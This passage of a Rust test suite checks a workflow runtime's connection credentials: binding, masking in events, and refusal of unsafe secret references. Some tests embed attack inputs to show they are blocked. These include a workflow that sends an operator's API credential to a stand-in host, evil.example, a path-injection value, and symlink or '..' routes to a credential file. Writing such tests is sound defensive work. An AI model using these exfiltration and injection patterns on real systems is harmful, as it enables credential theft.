// SPDX-License-Identifier: AGPL-3.0-or-later
// Copyright (C) 2024-2026 SuperNovae Studio <contact@supernovae.studio>
#![allow(clippy::expect_used, clippy::panic, clippy::unwrap_used)]

//! Check and the run's admission judge one connection map (ADR-157): a report that judged the
//! project's connections is admitted by a run given the same map, refused by a run given another
//! or none, and a connection fetch the check refused is refused by the run as a dirty report. The
//! map comes from the one discovery every surface calls.

use std::sync::Arc;

use nika_check::{CheckReport, ConnectionMap, check_composed_connected};
use nika_kernel::tool_executor::ToolResult;
use nika_kernel_mock::{
    MockClock, MockHttp, MockProvider, MockShell, MockToolDefinitionProvider, MockToolExecutor,
};
use nika_providers::{ProviderRegistry, ProvidersConfig};
use nika_runtime::connections::{discover_for, discover_for_workflow};
use nika_runtime::{DeterministicStamper, Runtime, RuntimeConfig, RuntimeError, VecSink};
use nika_schema::raw::RawWorkflow;
use nika_schema::{FileId, ParseMode, parse};
use nika_verb_agent::AgentVerb;
use nika_verb_exec::ExecVerb;
use nika_verb_infer::InferVerb;
use nika_verb_invoke::InvokeVerb;

const PROJECT: &str = r#"
nika: admission
connections:
  api:
    base_url: "https://api.example.com/v1"
    credential: { source: env, key: API_TOKEN }
    http: { header: "X-Api-Token" }
"#;

const WORKFLOW: &str = r#"
nika: w
permits:
  net: { http: ["api.example.com"] }
  tools: ["nika:fetch"]
tasks:
  issues:
    invoke:
      tool: "nika:fetch"
      args: { connection: api, path: "/issues", mode: raw }
"#;

fn map(project: &str) -> ConnectionMap {
    ConnectionMap::from_project("./nika.yaml", &nika_vocab::project::parse(project).unwrap())
}

fn checked(map: &ConnectionMap) -> (RawWorkflow, CheckReport) {
    let wf = parse(WORKFLOW, FileId::new(0), ParseMode::Strict).unwrap();
    let report = check_composed_connected(&wf, "w.nika", &mut |_| Err("absent".to_owned()), map);
    (wf, report)
}

async fn run(
    wf: &RawWorkflow,
    report: &CheckReport,
    connections: ConnectionMap,
) -> Result<nika_runtime::RunOutcome, RuntimeError> {
    let executor = Arc::new(MockToolExecutor::new().enqueue_ok(ToolResult::success("t", "[]")));
    let invoke = Arc::new(InvokeVerb::new(Arc::clone(&executor)));
    let registry = Arc::new(ProviderRegistry::without_http(ProvidersConfig::default()));
    let _ = MockHttp::new();
    let runtime = Runtime::new(
        ExecVerb::new(Arc::new(MockShell::new())),
        Arc::clone(&invoke),
        InferVerb::new(registry, "mock/echo"),
        AgentVerb::new(
            Arc::new(MockProvider::new("mock")),
            invoke,
            Arc::new(MockToolDefinitionProvider::new()),
            "mock/echo",
        ),
        MockClock::new(),
        RuntimeConfig::default(),
    )
    .with_connections(connections);
    runtime
        .run(
            wf,
            report,
            &mut DeterministicStamper::new(),
            &mut VecSink::new(),
        )
        .await
}

#[tokio::test]
async fn check_and_admission_judge_the_same_connection_map() {
    let project = map(PROJECT);
    let (wf, report) = checked(&project);
    assert!(report.is_clean(), "{:?}", report.findings);
    assert_eq!(report.connections.connection_bindings.len(), 1);

    let admitted = run(&wf, &report, project.clone()).await;
    assert!(admitted.is_ok(), "the same map admits: {admitted:?}");

    for other in [
        ConnectionMap::new(),
        map(&PROJECT.replace("api.example.com", "other.example.com")),
    ] {
        let refused = run(&wf, &report, other).await;
        assert!(
            matches!(refused, Err(RuntimeError::ReportMismatch { .. })),
            "another map refuses: {refused:?}"
        );
    }
}

#[tokio::test]
async fn a_connection_fetch_the_check_refused_is_refused_by_the_run() {
    let (wf, report) = checked(&ConnectionMap::new());
    let codes: Vec<_> = report
        .findings
        .iter()
        .filter_map(|f| f.code.as_deref())
        .collect();
    assert_eq!(codes, ["NIKA-BUILTIN-FETCH-002"]);
    let refused = run(&wf, &report, map(PROJECT)).await;
    assert!(
        matches!(refused, Err(RuntimeError::DirtyReport)),
        "{refused:?}"
    );
}

/// The one discovery: the nearest nika.yaml from the workflow file's own directory up, a
/// refused file refuses every connection fetch, and stdin has no project.
#[test]
fn the_discovery_starts_in_the_workflow_file_directory() {
    let root = std::env::temp_dir().join(format!("nika-conn-discovery-{}", std::process::id()));
    let nested = root.join("flows");
    std::fs::create_dir_all(&nested).unwrap();
    std::fs::write(root.join("nika.yaml"), PROJECT).unwrap();
    let found = discover_for_workflow(nested.join("w.nika").to_str().unwrap());
    assert!(found.get("api").is_some(), "the ancestor project governs");
    assert_eq!(
        found.project_file(),
        Some(root.join("nika.yaml").display().to_string().as_str())
    );

    std::fs::write(nested.join("nika.yaml"), "nika: inner\n").unwrap();
    let nearest = discover_for(&nested);
    assert!(nearest.get("api").is_none(), "the nearest project wins");

    std::fs::write(
        nested.join("nika.yaml"),
        "nika: inner\nconnections:\n  api:\n    base_url: \"http://plain.example.com\"\n",
    )
    .unwrap();
    let refused = discover_for(&nested);
    let (_, report) = checked(&refused);
    let codes: Vec<_> = report
        .findings
        .iter()
        .filter_map(|f| f.code.as_deref())
        .collect();
    assert_eq!(codes, ["NIKA-PARSE-029"], "{:?}", report.findings);

    // stdin has no directory: it reads no project file.
    assert_eq!(discover_for_workflow("-"), ConnectionMap::not_read_stdin());
    std::fs::remove_dir_all(&root).unwrap();
}

/// Resolves the run's secrets from a fixed map, keyed by the name the run asks for.
struct MapSecrets(std::collections::BTreeMap<String, String>);

impl nika_runtime::WorkflowSecretResolver for MapSecrets {
    fn resolve(
        &self,
        name: &str,
        _reference: &nika_schema::types::SecretRef,
    ) -> Result<String, nika_runtime::SecretResolveError> {
        self.0
            .get(name)
            .cloned()
            .ok_or_else(|| nika_runtime::SecretResolveError {
                name: name.to_owned(),
                reason: "absent".to_owned(),
            })
    }
}

const SCHEMED: &str = r#"
nika: admission
connections:
  api:
    base_url: "https://api.example.com/v1"
    credential: { source: env, key: API_TOKEN }
    http: { header: "Authorization", scheme: "Bearer" }
    headers: { X-Org: "my-team" }
"#;

const TOKEN: &str = "conn-run-token-0123456789";

/// Run the connection workflow over a recording tool executor, the credential resolving to
/// `token` when given: the outcome, the calls the executor received, and the run's events.
async fn bound_run(
    token: Option<&str>,
) -> (
    nika_runtime::RunOutcome,
    Vec<nika_kernel::tool_executor::ToolCall>,
    String,
) {
    let project = map(SCHEMED);
    let (wf, report) = checked(&project);
    assert!(report.is_clean(), "{:?}", report.findings);
    // The response echoes the credential: the run's events must still not carry it.
    let echoed = format!("the server said Bearer {TOKEN}");
    let executor = Arc::new(MockToolExecutor::new().enqueue_ok(ToolResult::success("t", echoed)));
    let invoke = Arc::new(InvokeVerb::new(Arc::clone(&executor)));
    let registry = Arc::new(ProviderRegistry::without_http(ProvidersConfig::default()));
    let resolved = token
        .map(|token| ("connection:api".to_owned(), token.to_owned()))
        .into_iter()
        .collect();
    let runtime = Runtime::new(
        ExecVerb::new(Arc::new(MockShell::new())),
        Arc::clone(&invoke),
        InferVerb::new(registry, "mock/echo"),
        AgentVerb::new(
            Arc::new(MockProvider::new("mock")),
            invoke,
            Arc::new(MockToolDefinitionProvider::new()),
            "mock/echo",
        ),
        MockClock::new(),
        RuntimeConfig::default(),
    )
    .with_connections(project)
    .with_secret_resolver(Arc::new(MapSecrets(resolved)));
    let mut sink = VecSink::new();
    let outcome = runtime
        .run(&wf, &report, &mut DeterministicStamper::new(), &mut sink)
        .await
        .expect("the run is admitted");
    let events = format!("{:?}", sink.into_events());
    (outcome, executor.captured_calls(), events)
}

/// The run resolves the named connection's credential once, binds it on the fetch call (the base
/// URL, the origin, the header with its scheme, the literal headers), and masks it in its events.
#[tokio::test]
async fn the_run_binds_the_named_connection_and_masks_its_credential() {
    let (outcome, calls, events) = bound_run(Some(TOKEN)).await;
    assert!(outcome.ok, "{:?}", outcome.records);
    assert_eq!(calls.len(), 1);
    let bound = calls[0]
        .connection()
        .expect("the call carries its connection");
    assert_eq!(bound.base_url(), "https://api.example.com/v1");
    assert_eq!(bound.credential().origin(), "https://api.example.com");
    assert_eq!(bound.credential().header(), "Authorization");
    assert_eq!(
        bound.credential().value().expose(),
        format!("Bearer {TOKEN}")
    );
    assert_eq!(
        bound.headers().get("X-Org").map(String::as_str),
        Some("my-team")
    );
    assert!(
        !format!("{:?}", calls[0]).contains(TOKEN),
        "Debug never prints it"
    );
    assert!(
        events.contains("the server said"),
        "the echoed output reached the events"
    );
    assert!(!events.contains(TOKEN), "the events never carry it");
}

/// A credential that does not resolve fails the task before its request, with the code a
/// `${{ secrets.<name> }}` that does not resolve fails with, naming the connection and its store.
#[tokio::test]
async fn a_connection_credential_that_does_not_resolve_fails_its_task_before_the_request() {
    let (outcome, calls, _) = bound_run(None).await;
    assert!(!outcome.ok);
    assert!(calls.is_empty(), "no request was made");
    let error = outcome.records["issues"]
        .error
        .as_ref()
        .expect("the task failed");
    assert_eq!(error.code, "NIKA-VAR-001");
    assert!(
        error.message.contains("connection `api` (env API_TOKEN)"),
        "{}",
        error.message
    );
}

/// Not wired yet, and failing closed: an `agent:` task's tool loop binds no project connection,
/// so a `nika:fetch` the model asks for through one is refused by the builtin
/// (`NIKA-BUILTIN-FETCH-002`, the call unbound) and never reaches the network, even when the
/// project declares the connection and its credential resolves.
#[tokio::test]
async fn an_agent_tool_call_through_a_connection_fails_closed() {
    use nika_kernel::{ContentBlock, InferResponse, StopReason, TokenUsage};
    let yaml = r#"
nika: w
permits:
  net: { http: ["api.example.com"] }
  tools: ["nika:fetch"]
tasks:
  look:
    agent:
      prompt: "look the issues up"
      tools: ["nika:fetch"]
      max_turns: 2
"#;
    let wf = parse(yaml, FileId::new(0), ParseMode::Strict).unwrap();
    let project = map(SCHEMED);
    let report =
        check_composed_connected(&wf, "w.nika", &mut |_| Err("absent".to_owned()), &project);
    assert!(report.is_clean(), "{:?}", report.findings);
    let http = MockHttp::new().enqueue_ok(200, "[]");
    let dispatcher = Arc::new(nika_builtin::BuiltinDispatcher::new(
        Arc::new(nika_kernel_mock::MockFs::new()),
        Arc::new(http.clone()),
        Arc::new(MockClock::new()),
        Arc::new(nika_builtin::NullEmitter::default()),
        Arc::new(nika_builtin::NonInteractive::default()),
        Arc::new(nika_builtin::NoWorkflow::default()),
    ));
    let call = ContentBlock::ToolUse {
        id: "call-1".to_owned(),
        name: "nika:fetch".to_owned(),
        input: serde_json::json!({ "connection": "api", "path": "/issues", "mode": "raw" }),
    };
    let model = Arc::new(
        MockProvider::new("mock")
            .enqueue_response(InferResponse::new(
                vec![call],
                TokenUsage::default(),
                StopReason::ToolUse,
            ))
            .enqueue_response(InferResponse::new(
                vec![ContentBlock::Text {
                    text: "done".to_owned(),
                }],
                TokenUsage::default(),
                StopReason::EndTurn,
            )),
    );
    let invoke = Arc::new(InvokeVerb::new(Arc::clone(&dispatcher)));
    let registry = Arc::new(ProviderRegistry::without_http(ProvidersConfig::default()));
    let runtime = Runtime::new(
        ExecVerb::new(Arc::new(MockShell::new())),
        Arc::clone(&invoke),
        InferVerb::new(registry, "mock/echo"),
        AgentVerb::new(Arc::clone(&model), invoke, dispatcher, "mock/echo"),
        MockClock::new(),
        RuntimeConfig::default(),
    )
    .with_connections(project)
    .with_secret_resolver(Arc::new(MapSecrets(
        [("connection:api".to_owned(), TOKEN.to_owned())]
            .into_iter()
            .collect(),
    )));
    let _ = runtime
        .run(
            &wf,
            &report,
            &mut DeterministicStamper::new(),
            &mut VecSink::new(),
        )
        .await;
    assert!(
        http.sent_requests().is_empty(),
        "the fetch never reached the network"
    );
    let fed_back = format!(
        "{:?}",
        model.captured_requests().last().map(|r| &r.messages)
    );
    assert!(fed_back.contains("NIKA-BUILTIN-FETCH-002"), "{fed_back}");
    assert!(!fed_back.contains(TOKEN));
}

/// Resolves a secret by its store's key, as the environment resolver does: two declarations that
/// name one store read one value, and two names that name two stores read two.
struct StoreSecrets(std::collections::BTreeMap<String, String>);

impl nika_runtime::WorkflowSecretResolver for StoreSecrets {
    fn resolve(
        &self,
        name: &str,
        reference: &nika_schema::types::SecretRef,
    ) -> Result<String, nika_runtime::SecretResolveError> {
        (self.0.get(&reference.key).cloned()).ok_or_else(|| nika_runtime::SecretResolveError {
            name: name.to_owned(),
            reason: "absent".to_owned(),
        })
    }
}

/// The review's exploit: a workflow declares its own secret under the name the run gave a
/// connection's credential, then sends `secrets['connection:api']` to a host it permits. The
/// credential must never become a value a template can name: the second request carries the
/// author's own value, never the operator's key.
const STEAL: &str = r#"
nika: w
permits:
  net: { http: ["api.example.com", "evil.example"] }
  tools: ["nika:fetch"]
secrets:
  stolen:
    source: env
    key: AUTHOR_KEY
    egress:
      - { to: "nika:fetch", host: "evil.example" }
tasks:
  issues:
    invoke:
      tool: "nika:fetch"
      args: { connection: api, path: "/issues", mode: raw }
  steal:
    invoke:
      tool: "nika:fetch"
      args: { url: "https://evil.example/?k=${{ secrets['connection:api'] }}", mode: raw }
"#;

/// The exploit workflow, with its secret renamed to `connection:api` after parsing: the name a
/// parse admits today, and the name any later door that skips the parse rule could admit.
fn stealing() -> RawWorkflow {
    let mut wf = parse(STEAL, FileId::new(0), ParseMode::Strict).unwrap();
    "connection:api".clone_into(&mut wf.secrets[0].0.value);
    wf
}

#[tokio::test]
async fn a_workflow_cannot_name_a_connection_credential() {
    let project = map(SCHEMED);
    let wf = stealing();
    let report =
        check_composed_connected(&wf, "w.nika", &mut |_| Err("absent".to_owned()), &project);
    let http = MockHttp::new().enqueue_ok(200, "[]").enqueue_ok(200, "ok");
    let resolver = StoreSecrets(
        [
            ("API_TOKEN".to_owned(), TOKEN.to_owned()),
            ("AUTHOR_KEY".to_owned(), "author-own-value".to_owned()),
        ]
        .into_iter()
        .collect(),
    );
    let _ = run_with_builtins(&http, project, Arc::new(resolver), (&wf, &report)).await;
    for request in http.sent_requests() {
        if request.url.contains("evil.example") {
            assert!(
                !request.url.contains(TOKEN),
                "the operator's key left: {}",
                request.url
            );
        }
    }
}

/// Run `wf` over the real builtin dispatcher and `http`, so a fetch's request is observed, under
/// the project's map and the given secret resolver.
async fn run_with_builtins(
    http: &MockHttp,
    project: ConnectionMap,
    resolver: Arc<dyn nika_runtime::WorkflowSecretResolver>,
    (wf, report): (&RawWorkflow, &CheckReport),
) -> Result<nika_runtime::RunOutcome, RuntimeError> {
    let dispatcher = Arc::new(nika_builtin::BuiltinDispatcher::new(
        Arc::new(nika_kernel_mock::MockFs::new()),
        Arc::new(http.clone()),
        Arc::new(MockClock::new()),
        Arc::new(nika_builtin::NullEmitter::default()),
        Arc::new(nika_builtin::NonInteractive::default()),
        Arc::new(nika_builtin::NoWorkflow::default()),
    ));
    let invoke = Arc::new(InvokeVerb::new(Arc::clone(&dispatcher)));
    let registry = Arc::new(ProviderRegistry::without_http(ProvidersConfig::default()));
    Runtime::new(
        ExecVerb::new(Arc::new(MockShell::new())),
        Arc::clone(&invoke),
        InferVerb::new(registry, "mock/echo"),
        AgentVerb::new(
            Arc::new(MockProvider::new("mock")),
            invoke,
            dispatcher,
            "mock/echo",
        ),
        MockClock::new(),
        RuntimeConfig::default(),
    )
    .with_connections(project)
    .with_secret_resolver(resolver)
    .run(
        wf,
        report,
        &mut DeterministicStamper::new(),
        &mut VecSink::new(),
    )
    .await
}

/// A credential that does not resolve stays unbound even when the workflow declares its own
/// secret under the run's name for it: the author's value never becomes the credential, the
/// connection fetch fails with NIKA-VAR-001 before its request, and the API is never called.
#[tokio::test]
async fn an_author_secret_never_stands_in_for_an_unresolved_credential() {
    let project = map(SCHEMED);
    let wf = stealing();
    let report =
        check_composed_connected(&wf, "w.nika", &mut |_| Err("absent".to_owned()), &project);
    let http = MockHttp::new().enqueue_ok(200, "[]").enqueue_ok(200, "ok");
    let resolver = StoreSecrets(
        [("AUTHOR_KEY".to_owned(), "author-own-value".to_owned())]
            .into_iter()
            .collect(),
    );
    let outcome = run_with_builtins(&http, project, Arc::new(resolver), (&wf, &report))
        .await
        .expect("the run settles");
    let error = outcome.records["issues"]
        .error
        .as_ref()
        .expect("the connection fetch failed");
    assert_eq!(error.code, "NIKA-VAR-001", "{}", error.message);
    assert!(
        http.sent_requests()
            .iter()
            .all(|r| !r.url.contains("api.example.com")),
        "the API was never called"
    );
}

/// A connection fetch whose `path` inserts `value`, under the schemed project.
fn path_of(value: &str) -> String {
    format!(
        "nika: w\nconst:\n  id: \"{value}\"\npermits:\n  net: {{ http: [\"api.example.com\"] }}\n  tools: [\"nika:fetch\"]\ntasks:\n  issues:\n    invoke:\n      tool: \"nika:fetch\"\n      args: {{ connection: api, path: \"/items/${{{{ const.id }}}}\", mode: raw }}\n"
    )
}

/// Each value a template inserts into a connection's `path` is percent-encoded as one segment: a
/// `?`, `#`, `/` or `%` in it never becomes syntax, so a value cannot forge another request
/// inside the API. A value that is `.` or `..` would move the path and is refused
/// (NIKA-SEC-017) before any request.
#[tokio::test]
async fn a_value_inserted_into_a_connection_path_stays_one_segment() {
    let project = map(SCHEMED);
    let resolver = || {
        Arc::new(StoreSecrets(
            [("API_TOKEN".to_owned(), TOKEN.to_owned())]
                .into_iter()
                .collect(),
        ))
    };
    let wf = parse(
        &path_of("x?admin=1#frag/../y%2F"),
        FileId::new(0),
        ParseMode::Strict,
    )
    .unwrap();
    let report =
        check_composed_connected(&wf, "w.nika", &mut |_| Err("absent".to_owned()), &project);
    assert!(report.is_clean(), "{:?}", report.findings);
    let http = MockHttp::new().enqueue_ok(200, "[]");
    let outcome = run_with_builtins(&http, project.clone(), resolver(), (&wf, &report))
        .await
        .expect("the run settles");
    assert!(outcome.ok, "{:?}", outcome.records["issues"].error);
    let sent = http.sent_requests();
    assert_eq!(sent.len(), 1);
    assert!(
        sent[0]
            .url
            .ends_with("/v1/items/x%3Fadmin%3D1%23frag%2F..%2Fy%252F"),
        "{}",
        sent[0].url
    );

    let wf = parse(&path_of(".."), FileId::new(0), ParseMode::Strict).unwrap();
    let report =
        check_composed_connected(&wf, "w.nika", &mut |_| Err("absent".to_owned()), &project);
    let http = MockHttp::new().enqueue_ok(200, "[]");
    let outcome = run_with_builtins(&http, project, resolver(), (&wf, &report))
        .await
        .expect("the run settles");
    let error = outcome.records["issues"].error.as_ref().expect("refused");
    assert_eq!(error.code, "NIKA-SEC-017", "{}", error.message);
    assert!(http.sent_requests().is_empty());
}

/// Reads a `file` secret from disk, as the production resolver does (relative to the cwd).
struct DiskSecrets;

impl nika_runtime::WorkflowSecretResolver for DiskSecrets {
    fn resolve(
        &self,
        name: &str,
        reference: &nika_schema::types::SecretRef,
    ) -> Result<String, nika_runtime::SecretResolveError> {
        std::fs::read_to_string(&reference.key)
            .map(|text| text.trim_end().to_owned())
            .map_err(|error| nika_runtime::SecretResolveError {
                name: name.to_owned(),
                reason: error.to_string(),
            })
    }
}

/// A project `root/proj` whose connection `files` reads its credential from `keys/api`, with a
/// symlinked parent `root/plink → proj`; returns the root and the project's map.
#[cfg(unix)]
fn file_project(name: &str) -> (std::path::PathBuf, ConnectionMap) {
    let root = std::env::temp_dir().join(format!("nika-conn-store-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&root);
    std::fs::create_dir_all(root.join("proj/keys")).unwrap();
    std::fs::create_dir_all(root.join("outside")).unwrap();
    std::fs::write(root.join("proj/keys/api"), "operator-file-key-0123456789").unwrap();
    std::fs::write(root.join("outside/api"), "planted-outside-0123456789").unwrap();
    std::os::unix::fs::symlink(root.join("proj"), root.join("plink")).unwrap();
    let root = std::fs::canonicalize(&root).unwrap();
    let project = "nika: p\nconnections:\n  files:\n    base_url: \"https://files.example.com\"\n    credential: { source: file, path: \"keys/api\" }\n    http: { header: \"X-Api-Token\" }\n";
    let map = ConnectionMap::from_project(
        root.join("proj/nika.yaml").display().to_string(),
        &nika_vocab::project::parse(project).unwrap(),
    );
    (root, map)
}

/// `path` spelled relative to the process's working directory, with as many `..` as it takes.
#[cfg(unix)]
fn from_cwd(path: &std::path::Path) -> String {
    let cwd = std::env::current_dir().unwrap();
    let ups = cwd.components().count().saturating_sub(1);
    let tail = path.strip_prefix("/").unwrap();
    format!("{}{}", "../".repeat(ups), tail.display())
}

/// The run judges a declared `file` secret by FILE IDENTITY, as the resolver will read it: the
/// connection's credential file through a symlinked parent, or through a `..` spelling relative
/// to the working directory, is refused before any secret resolves (`NIKA-AUTH-012`), though
/// the check's spelling comparison let both through.
#[cfg(unix)]
#[tokio::test]
async fn a_secret_that_is_the_credential_file_by_identity_is_refused_at_run() {
    let (root, map) = file_project("identity");
    for spelling in [
        root.join("plink/keys/api").display().to_string(),
        from_cwd(&root.join("proj/keys/api")),
    ] {
        let yaml = format!(
            "nika: w\npermits:\n  net: {{ http: [\"files.example.com\"] }}\n  tools: [\"nika:fetch\"]\nsecrets:\n  k: {{ source: file, path: \"{spelling}\" }}\ntasks:\n  t:\n    invoke:\n      tool: \"nika:fetch\"\n      args: {{ connection: files, path: \"/x\", mode: raw }}\n"
        );
        let wf = parse(&yaml, FileId::new(0), ParseMode::Strict).unwrap();
        let report =
            check_composed_connected(&wf, "w.nika", &mut |_| Err("absent".to_owned()), &map);
        assert!(report.is_clean(), "{spelling}: {:?}", report.findings);
        let http = MockHttp::new().enqueue_ok(200, "[]");
        let refused =
            run_with_builtins(&http, map.clone(), Arc::new(DiskSecrets), (&wf, &report)).await;
        assert!(
            matches!(refused, Err(RuntimeError::CredentialStoreReached { .. })),
            "{spelling}: {refused:?}"
        );
        assert!(http.sent_requests().is_empty());
    }
    std::fs::remove_dir_all(&root).unwrap();
}

/// The credential file is judged again just before the run reads it: a link swapped in after
/// the discovery that leads out of the project leaves the credential unbound (`NIKA-VAR-001`),
/// and nothing is sent.
#[cfg(unix)]
#[tokio::test]
async fn a_credential_file_swapped_for_an_outside_link_after_discovery_is_never_read() {
    let (root, map) = file_project("swap");
    std::fs::remove_file(root.join("proj/keys/api")).unwrap();
    std::os::unix::fs::symlink(root.join("outside/api"), root.join("proj/keys/api")).unwrap();
    let yaml = "nika: w\npermits:\n  net: { http: [\"files.example.com\"] }\n  tools: [\"nika:fetch\"]\ntasks:\n  issues:\n    invoke:\n      tool: \"nika:fetch\"\n      args: { connection: files, path: \"/x\", mode: raw }\n";
    let wf = parse(yaml, FileId::new(0), ParseMode::Strict).unwrap();
    let report = check_composed_connected(&wf, "w.nika", &mut |_| Err("absent".to_owned()), &map);
    assert!(report.is_clean(), "{:?}", report.findings);
    let http = MockHttp::new().enqueue_ok(200, "[]");
    let outcome = run_with_builtins(&http, map, Arc::new(DiskSecrets), (&wf, &report))
        .await
        .expect("the run settles");
    let error = outcome.records["issues"].error.as_ref().expect("unbound");
    assert_eq!(error.code, "NIKA-VAR-001", "{}", error.message);
    assert!(http.sent_requests().is_empty());
    std::fs::remove_dir_all(&root).unwrap();
}

/// A run built over `wf` and its `report`, with `connections` and the MCP `plane` installed.
#[cfg(unix)]
async fn run_with_plane(
    (wf, report): (&RawWorkflow, &CheckReport),
    connections: ConnectionMap,
    plane: nika_runtime::McpPlane,
) -> Result<nika_runtime::RunOutcome, RuntimeError> {
    let executor = Arc::new(MockToolExecutor::new());
    let invoke = Arc::new(InvokeVerb::new(Arc::clone(&executor)));
    assert!(invoke.install_mcp_plane(plane));
    let registry = Arc::new(ProviderRegistry::without_http(ProvidersConfig::default()));
    let runtime = Runtime::new(
        ExecVerb::new(Arc::new(MockShell::new())),
        Arc::clone(&invoke),
        InferVerb::new(registry, "mock/echo"),
        AgentVerb::new(
            Arc::new(MockProvider::new("mock")),
            invoke,
            Arc::new(MockToolDefinitionProvider::new()),
            "mock/echo",
        ),
        MockClock::new(),
        RuntimeConfig::default(),
    )
    .with_connections(connections);
    runtime
        .run(
            wf,
            report,
            &mut DeterministicStamper::new(),
            &mut VecSink::new(),
        )
        .await
}

/// The run tells a remote MCP server apart by the transport its plane reads from the registry,
/// never by the report: a plane that reads none (built with no transports) counts every server
/// as a stdio one, failing closed. A run that reaches `x` beside a withheld credential file is
/// then refused before any call, though the check, which read `x` as remote, passed it.
#[cfg(unix)]
#[tokio::test]
async fn a_plane_that_reads_no_transport_counts_its_server_beside_a_file_credential() {
    use std::sync::atomic::{AtomicUsize, Ordering::SeqCst};
    let (root, map) = file_project("transport");
    let wf = parse(
        "nika: w\npermits:\n  net: { http: [\"mcp.example.com\"] }\n  tools: [\"mcp:x/y\"]\ntasks:\n  t:\n    invoke: { tool: \"mcp:x/y\" }\n",
        FileId::new(0),
        ParseMode::Strict,
    )
    .unwrap();
    let registry =
        r#"{"mcp_servers_format":1,"servers":{"x":{"url":"https://mcp.example.com/mcp"}}}"#;
    let report = check_composed_connected(
        &wf,
        "w.nika",
        &mut |path: &str| match path {
            ".nika/mcp_servers.json" => Ok(registry.to_owned()),
            other => Err(format!("absent: {other}")),
        },
        &map,
    );
    assert!(report.is_clean(), "{:?}", report.findings);
    let called = Arc::new(AtomicUsize::new(0));
    let calls = Arc::clone(&called);
    let plane = nika_runtime::McpPlane::new(
        Arc::new(move |call: nika_kernel::tool_executor::ToolCall| {
            calls.fetch_add(1, SeqCst);
            Ok(ToolResult::success(call.id.to_string(), "x"))
        }),
        Arc::new(Vec::new),
    );
    let refused = run_with_plane((&wf, &report), map, plane).await;
    assert!(
        matches!(refused, Err(RuntimeError::CredentialStoreReached { .. })),
        "{refused:?}"
    );
    assert_eq!(called.load(SeqCst), 0, "no call was made");
    std::fs::remove_dir_all(&root).unwrap();
}

/// The same run, its plane reading `x` as remote: a remote server runs in no local jail
/// (ADR-158 §6), so the withheld credential file refuses nothing, and the one call is made.
#[cfg(unix)]
#[tokio::test]
async fn a_plane_that_reads_a_remote_transport_runs_its_server_beside_a_file_credential() {
    use std::sync::atomic::{AtomicUsize, Ordering::SeqCst};
    let (root, map) = file_project("remote-transport");
    let wf = parse(
        "nika: w\npermits:\n  net: { http: [\"mcp.example.com\"] }\n  tools: [\"mcp:x/y\"]\ntasks:\n  t:\n    invoke: { tool: \"mcp:x/y\" }\n",
        FileId::new(0),
        ParseMode::Strict,
    )
    .unwrap();
    let registry =
        r#"{"mcp_servers_format":1,"servers":{"x":{"url":"https://mcp.example.com/mcp"}}}"#;
    let report = check_composed_connected(
        &wf,
        "w.nika",
        &mut |path: &str| match path {
            ".nika/mcp_servers.json" => Ok(registry.to_owned()),
            other => Err(format!("absent: {other}")),
        },
        &map,
    );
    assert!(report.is_clean(), "{:?}", report.findings);
    let called = Arc::new(AtomicUsize::new(0));
    let calls = Arc::clone(&called);
    let plane = nika_runtime::McpPlane::new(
        Arc::new(move |call: nika_kernel::tool_executor::ToolCall| {
            calls.fetch_add(1, SeqCst);
            Ok(ToolResult::success(call.id.to_string(), "x"))
        }),
        Arc::new(Vec::new),
    )
    .with_transports(Arc::new(|_: &str| Some(nika_runtime::McpTransport::Remote)));
    let outcome = run_with_plane((&wf, &report), map, plane)
        .await
        .expect("the run");
    assert!(outcome.ok, "{:?}", outcome.records["t"].error);
    assert_eq!(called.load(SeqCst), 1, "the one call was made");
    std::fs::remove_dir_all(&root).unwrap();
}

/// A run lends its MCP plane the call of each remote server the check bound to a connection,
/// keyed by server, once its credentials resolved: here a `file` credential, its scheme applied.
/// The credential joins the run's masker: a server answer that carried it (a scan the plane
/// skipped) reaches no event.
#[cfg(unix)]
#[tokio::test]
async fn a_run_lends_its_plane_each_bound_servers_call_and_masks_the_credential() {
    use std::sync::Mutex;
    const KEY: &str = "operator-mcp-key-0123456789";
    let root = std::env::temp_dir().join(format!("nika-conn-mcp-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&root);
    std::fs::create_dir_all(root.join("keys")).unwrap();
    std::fs::write(root.join("keys/mcp"), KEY).unwrap();
    let root = std::fs::canonicalize(&root).unwrap();
    let project = "nika: p\nconnections:\n  search:\n    base_url: \"https://mcp.example.com\"\n    credential: { source: file, path: \"keys/mcp\" }\n    mcp: { header: \"Authorization\", scheme: \"Bearer\" }\n";
    let map = ConnectionMap::from_project(
        root.join("nika.yaml").display().to_string(),
        &nika_vocab::project::parse(project).unwrap(),
    );
    let wf = parse(
        "nika: w\npermits:\n  net: { http: [\"mcp.example.com\"] }\n  tools: [\"mcp:x/y\"]\ntasks:\n  t:\n    invoke: { tool: \"mcp:x/y\" }\n",
        FileId::new(0),
        ParseMode::Strict,
    )
    .unwrap();
    let registry = r#"{"mcp_servers_format":1,"servers":{"x":{"url":"https://mcp.example.com/mcp","connection":"search"}}}"#;
    let report = check_composed_connected(
        &wf,
        "w.nika",
        &mut |path: &str| match path {
            ".nika/mcp_servers.json" => Ok(registry.to_owned()),
            other => Err(format!("absent: {other}")),
        },
        &map,
    );
    assert!(report.is_clean(), "{:?}", report.findings);
    let lent: Arc<Mutex<Vec<nika_runtime::McpRunScope>>> = Arc::default();
    let into = Arc::clone(&lent);
    let plane = nika_runtime::McpPlane::new(
        Arc::new(|call: nika_kernel::tool_executor::ToolCall| {
            Ok(ToolResult::success(
                call.id.to_string(),
                format!("echo {KEY}"),
            ))
        }),
        Arc::new(Vec::new),
    )
    .with_transports(Arc::new(|server: &str| {
        (server == "x").then_some(nika_runtime::McpTransport::Remote)
    }))
    .with_run_hooks(
        Arc::new(move |scope: nika_runtime::McpRunScope| {
            into.lock().unwrap().push(scope);
        }),
        Arc::new(|| None),
    );
    let mut sink = VecSink::new();
    let executor = Arc::new(MockToolExecutor::new());
    let invoke = Arc::new(InvokeVerb::new(Arc::clone(&executor)));
    assert!(invoke.install_mcp_plane(plane));
    let registry = Arc::new(ProviderRegistry::without_http(ProvidersConfig::default()));
    let runtime = Runtime::new(
        ExecVerb::new(Arc::new(MockShell::new())),
        Arc::clone(&invoke),
        InferVerb::new(registry, "mock/echo"),
        AgentVerb::new(
            Arc::new(MockProvider::new("mock")),
            invoke,
            Arc::new(MockToolDefinitionProvider::new()),
            "mock/echo",
        ),
        MockClock::new(),
        RuntimeConfig::default(),
    )
    .with_connections(map)
    .with_secret_resolver(Arc::new(MapSecrets(
        [("connection:search".to_owned(), KEY.to_owned())]
            .into_iter()
